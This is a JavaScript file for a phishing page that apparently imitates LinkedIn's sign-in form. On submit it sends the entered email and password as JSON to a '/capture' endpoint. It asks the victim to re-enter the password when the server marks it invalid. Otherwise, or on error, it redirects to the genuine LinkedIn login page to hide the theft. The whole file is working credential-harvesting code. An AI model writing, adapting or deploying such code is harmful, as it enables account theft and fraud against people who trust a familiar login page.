const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const signInBtn = document.getElementById('signInBtn');
const errMsg = document.getElementById('errMsg');
const pwdWrap = document.getElementById('pwdWrap');
const emailWrap = document.getElementById('emailWrap');

[emailField, passwordField].forEach(function (inp) {
    const wrap = inp.closest('.li-input-wrapper');
    const update = function () { wrap.classList.toggle('filled', inp.value.length > 0); };
    inp.addEventListener('input', function () {
        update();
        wrap.classList.remove('error');
        errMsg.classList.remove('show');
    });
    inp.addEventListener('focus', update);
    inp.addEventListener('blur', update);
    update();
});

document.getElementById('togglePwd').addEventListener('click', function () {
    const isPwd = passwordField.type === 'password';
    passwordField.type = isPwd ? 'text' : 'password';
    this.textContent = isPwd ? 'Hide' : 'Show';
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value.trim();
    var p = passwordField.value;
    if (!u || !p) return;

    signInBtn.disabled = true;
    signInBtn.textContent = 'Signing in...';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            errMsg.classList.add('show');
            pwdWrap.classList.add('error');
            passwordField.value = '';
            pwdWrap.classList.remove('filled');
            signInBtn.disabled = false;
            signInBtn.textContent = 'Sign in';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://www.linkedin.com/login';
        }
    })
    .catch(function () { window.location.href = 'https://www.linkedin.com/login'; });
});

document.querySelectorAll('a[href="#"], .social-btn, .join-btn').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
